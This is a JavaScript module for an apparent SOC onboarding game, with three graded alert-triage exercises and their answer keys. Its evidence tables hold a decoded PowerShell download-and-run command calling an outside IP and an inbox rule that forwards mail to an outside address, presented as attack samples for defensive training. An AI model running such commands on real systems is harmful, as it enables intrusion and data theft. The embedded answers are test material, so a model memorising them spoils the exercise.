// PATCH & PIXEL — SOC onboarding: a real, stateful alert-triage exercise.
// The full SIEM is planned (see report). This module is the first playable piece: three training alerts
// with evidence you must pivot into, a verdict, a MITRE ATT&CK technique, a response and notes, all graded.
import { G, esc, addXP, achieve, save, hooks } from "./state.js";

export const MITRE = {
  "T1110.003": "T1110.003 Password Spraying", "T1110.001": "T1110.001 Password Guessing", "T1059.001": "T1059.001 Command and Scripting Interpreter: PowerShell",
  "T1566.001": "T1566.001 Phishing: Spearphishing Attachment", "T1114.003": "T1114.003 Email Forwarding Rule", "T1078": "T1078 Valid Accounts",
  "T1091": "T1091 Replication Through Removable Media", "none": "No adversary technique (benign activity)",
};
export const VERDICTS = { tp: "True positive: malicious activity", btp: "Benign true positive: real activity, authorised", fp: "False positive: detection logic misfired" };
export const RESPONSES = { esc_ir: "Escalate to Incident Response", contain_acct: "Disable account, reset password, revoke sessions", isolate: "Isolate the endpoint", close_tune: "Close and request a detection tuning", close: "Close: no action needed" };

const T = (cols, rows) => ({ cols, rows });
export const SOC_ALERTS = [
  { id: "A-1001", sev: "High", rule: "Many failed sign-ins followed by a success", time: "02:14", entity: "jwong@northstar.com",
    summary: "23 failed sign-ins for jwong in 4 minutes from 203.0.113.50, then a successful sign-in from the same IP.",
    pivots: {
      user: { n: "Sign-ins for jwong (last 24h)", t: T(["Time", "Result", "Source IP", "Location", "Client"], [["02:10–02:13", "Failure ×23 (bad password)", "203.0.113.50", "Unknown VPS", "Legacy IMAP"], ["02:14", "Success", "203.0.113.50", "Unknown VPS", "Legacy IMAP"], ["Yesterday 16:52", "Success", "10.20.3.71", "Halifax, CA", "Outlook"]]) },
      ip: { n: "Everything from 203.0.113.50", t: T(["Time", "Account", "Result"], [["02:01", "ppatel", "Failure ×3"], ["02:03", "mokafor", "Failure ×3"], ["02:05", "lnguyen", "Failure ×3"], ["02:07", "gfraser", "Failure ×3"], ["02:10", "jwong", "Failure ×23 then Success"], ["…", "15 accounts total", "1 success"]]) },
      mail: { n: "Mailbox activity after 02:14", t: T(["Time", "Operation", "Details"], [["02:16", "New-InboxRule", "Forward all mail containing 'invoice' to recover.acct@protonmail.example"], ["02:17", "Set-InboxRule", "Mark forwarded items as read, move to RSS Feeds folder"]]) },
    },
    key: ["user", "ip", "mail"], answer: { verdict: "tp", mitre: ["T1110.003", "T1114.003", "T1078"], resp: ["contain_acct", "esc_ir"] }, iocs: ["203.0.113.50", "protonmail", "inbox rule", "spray"],
    lesson: "A few failures across many accounts from one IP is password spraying (T1110.003). One account fell, and the attacker immediately set a forwarding rule (T1114.003). Contain the account now and hand it to Incident Response: they'll check what was read and remove the rule." },
  { id: "A-1002", sev: "High", rule: "Office application spawned encoded PowerShell", time: "10:41", entity: "NS-LT-0207 (mokafor)",
    summary: "WINWORD.EXE started powershell.exe with an -EncodedCommand argument on NS-LT-0207.",
    pivots: {
      tree: { n: "Process tree", t: T(["Process", "Parent", "Command line"], [["OUTLOOK.EXE", "explorer.exe", "\"OUTLOOK.EXE\""], ["WINWORD.EXE", "OUTLOOK.EXE", "WINWORD.EXE /n \"...\\Content.Outlook\\Remittance_Advice.docm\""], ["powershell.exe", "WINWORD.EXE", "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBi..."]]) },
      decode: { n: "Decoded command", t: T(["Decoded (Base64 / UTF-16LE)"], [["IEX (New-Object Net.WebClient).DownloadString('http://45.133.12.77/a.ps1')"]]) },
      net: { n: "Network connections from powershell.exe", t: T(["Time", "Destination", "Port", "Bytes out"], [["10:41:07", "45.133.12.77", "80", "1.2 KB"], ["10:41:09", "45.133.12.77", "443", "48 KB (repeating every 60s)"]]) },
      mail: { n: "Email that delivered the file", t: T(["From", "Subject", "SPF"], [["accounts@remit-advice.example", "Remittance advice 4471", "fail"]]) },
    },
    key: ["tree", "decode", "net"], answer: { verdict: "tp", mitre: ["T1059.001", "T1566.001"], resp: ["isolate", "esc_ir"] }, iocs: ["45.133.12.77", "docm", "encoded", "winword"],
    lesson: "Word launching hidden, encoded PowerShell that downloads and runs a script is classic macro malware. The repeating outbound connection means it's still active, so isolating the endpoint is right here (unlike a quarantined file). Technique: PowerShell (T1059.001), delivered by a phishing attachment (T1566.001)." },
  { id: "A-1003", sev: "Medium", rule: "Encoded PowerShell on a server", time: "03:00", entity: "FS01 (svc-sccm)",
    summary: "powershell.exe with -EncodedCommand ran on file server FS01 as svc-sccm.",
    pivots: {
      tree: { n: "Process tree", t: T(["Process", "Parent", "Signer"], [["CcmExec.exe", "services.exe", "Microsoft Corporation (valid)"], ["powershell.exe", "CcmExec.exe", "Microsoft Corporation (valid)"]]) },
      decode: { n: "Decoded command", t: T(["Decoded"], [["Get-ChildItem D:\\Shares -Recurse | Where LastAccessTime -lt (Get-Date).AddYears(-3) | Export-Csv C:\\Reports\\stale-files.csv"]]) },
      change: { n: "Change calendar", t: T(["Change", "Window", "Owner"], [["CHG-1042: Quarterly stale-file report on FS01 via SCCM", "Every 1st Thursday 03:00", "Marcus (Infrastructure)"]]) },
      history: { n: "Same alert, last 90 days", t: T(["Date", "Host", "Outcome"], [["Sep 4", "FS01", "Closed: benign (CHG-1042)"], ["Oct 2", "FS01", "Closed: benign (CHG-1042)"], ["Nov 6", "FS01", "Closed: benign (CHG-1042)"]]) },
    },
    key: ["tree", "change"], answer: { verdict: "btp", mitre: ["none", "T1059.001"], resp: ["close_tune"] }, iocs: ["chg-1042", "sccm", "ccmexec", "scheduled"],
    lesson: "The behaviour is real (encoded PowerShell) but authorised: a signed management agent running a documented change at the documented time, and it fires every month. That's a benign true positive. Close it with the evidence and ask for the rule to be tuned so the team isn't paged for CHG-1042 again." },
];

const S = () => (G.s.soc ||= { done: {}, pivots: {}, sel: "A-1001", onboarded: false });
export function socRender(say) {
  const st = S(), a = SOC_ALERTS.find(x => x.id === st.sel) || SOC_ALERTS[0], piv = st.pivots[a.id] || [], res = st.done[a.id];
  const list = SOC_ALERTS.map(x => `<button class="trow ${x.id === a.id ? "on" : ""}" data-a="soc-sel" data-v="${x.id}"><span class="pill ${x.sev === "High" ? "red" : "amber"}">${x.sev}</span><span class="mono">${x.id}</span>${st.done[x.id] ? `<span class="pill ${st.done[x.id].score >= 70 ? "green" : "soft"}">${st.done[x.id].score}%</span>` : ""}<b>${esc(x.rule)}</b><small>${esc(x.entity)} · ${x.time}</small></button>`).join("");
  let d = `<header><div class="row0"><span class="pill ${a.sev === "High" ? "red" : "amber"}">${a.sev}</span><span class="mono">${a.id}</span><span class="muted">${a.time}</span></div><h2>${esc(a.rule)}</h2></header><div class="msg">${esc(a.summary)}</div>
   <div class="panel"><h4>Investigate <small class="muted">Pivot into related data before you decide. Each view is logged.</small></h4><div class="row">${Object.entries(a.pivots).map(([k, p]) => `<button class="btn ${piv.includes(k) ? "on" : ""}" data-a="soc-piv" data-v="${k}">${esc(p.n)}</button>`).join("")}</div>
   ${piv.map(k => { const p = a.pivots[k]; return `<h4 class="ph">${esc(p.n)}</h4><div class="scroll"><table class="tbl"><thead><tr>${p.t.cols.map(c => `<th>${esc(c)}</th>`).join("")}</tr></thead><tbody>${p.t.rows.map(r => `<tr>${r.map(c => `<td class="${/45\.133|203\.0\.113|protonmail|hidden -enc|Failure ×23|DownloadString/.test(c) ? "flagv" : ""}">${esc(c)}</td>`).join("")}</tr>`).join("")}</tbody></table></div>`; }).join("")}</div>`;
  if (!res) d += `<div class="panel good"><h4>Decide and document</h4><label>Verdict<select id="socV"><option value="">Choose…</option>${Object.entries(VERDICTS).map(([k, v]) => `<option value="${k}">${v}</option>`).join("")}</select></label>
   <label>Primary MITRE ATT&CK technique<select id="socM"><option value="">Choose…</option>${Object.entries(MITRE).map(([k, v]) => `<option value="${k}">${v}</option>`).join("")}</select></label>
   <label>Response<select id="socR"><option value="">Choose…</option>${Object.entries(RESPONSES).map(([k, v]) => `<option value="${k}">${v}</option>`).join("")}</select></label>
   <label>Analyst notes <small class="muted">Indicators you found and why you decided this.</small><textarea id="socN" rows="3"></textarea></label><button class="btn primary" data-a="soc-submit">Submit triage</button></div>`;
  else d += `<div class="panel good"><h4>Graded: ${res.score}%</h4><table class="res">${res.parts.map(([n, v]) => `<tr><td>${esc(n)}</td><td class="num">${v}</td></tr>`).join("")}</table><p class="hl"><b>Debrief.</b> ${esc(a.lesson)}</p><button class="btn" data-a="soc-retry">Try this alert again</button></div>`;
  const all = SOC_ALERTS.every(x => st.done[x.id]);
  const intro = `<div class="panel hint"><h4>SOC onboarding with Alex</h4><p>Triage loop: <b>read the alert → pivot into evidence → decide true/false positive → map the technique → respond → document</b>. These are training alerts built from real attack patterns. ${all ? (st.onboarded ? "Onboarding complete. Live SIEM shifts are the next phase of development." : "") : `Progress: ${Object.keys(st.done).length}/3.`}</p></div>`;
  return `<div class="hl2"><aside><div class="tlist" data-keep-scroll>${list}</div></aside><section class="tdet" data-keep-scroll>${intro}${d}</section></div>`;
}
export function socAction(a, v, wEl) {
  const st = S(), al = SOC_ALERTS.find(x => x.id === st.sel);
  if (a === "soc-sel") { st.sel = v; return null; }
  if (a === "soc-piv") { const p = (st.pivots[al.id] ||= []); if (!p.includes(v)) p.push(v); return null; }
  if (a === "soc-retry") { delete st.done[al.id]; st.pivots[al.id] = []; return null; }
  if (a === "soc-submit") {
    const val = (id) => wEl.querySelector("#" + id).value, V = val("socV"), M = val("socM"), Rr = val("socR"), N = val("socN").toLowerCase();
    if (!V || !M || !Rr) return { t: "Choose a verdict, a technique and a response.", k: "bad" };
    if (N.trim().length < 15) return { t: "Write analyst notes: indicators and reasoning.", k: "bad" };
    const piv = st.pivots[al.id] || [], keyHit = al.key.filter(k => piv.includes(k)).length;
    const parts = [
      [`Evidence reviewed (${keyHit}/${al.key.length} key views)`, Math.round(25 * keyHit / al.key.length)],
      [V === al.answer.verdict ? "Correct verdict" : `Verdict should be: ${VERDICTS[al.answer.verdict]}`, V === al.answer.verdict ? 30 : 0],
      [al.answer.mitre.includes(M) ? (M === al.answer.mitre[0] ? "Best-fit technique" : "Acceptable technique") : `Technique: ${MITRE[al.answer.mitre[0]]} fits best`, al.answer.mitre.includes(M) ? (M === al.answer.mitre[0] ? 20 : 14) : 0],
      [al.answer.resp.includes(Rr) ? "Appropriate response" : `Better response: ${RESPONSES[al.answer.resp[0]]}`, al.answer.resp.includes(Rr) ? 15 : 0],
      [al.iocs.some(i => N.includes(i)) ? "Notes cite indicators" : "Notes should cite indicators (IPs, files, change IDs…)", al.iocs.some(i => N.includes(i)) ? 10 : 0],
    ];
    const score = parts.reduce((s, p) => s + p[1], 0);
    st.done[al.id] = { score, parts: parts.map(([n, x]) => [n, "+" + x]) };
    addXP(Math.round(score * 1.2), "SOC triage " + al.id); hooks.sfx(score >= 70 ? "complete" : "bad");
    if (SOC_ALERTS.every(x => st.done[x.id]) && !st.onboarded) { st.onboarded = true; addXP(100, "SOC onboarding complete"); achieve("soc", "SOC onboarding complete"); }
    save(); return { t: `Graded ${score}%. Read the debrief.`, k: score >= 70 ? "good" : "" };
  }
  return null;
}
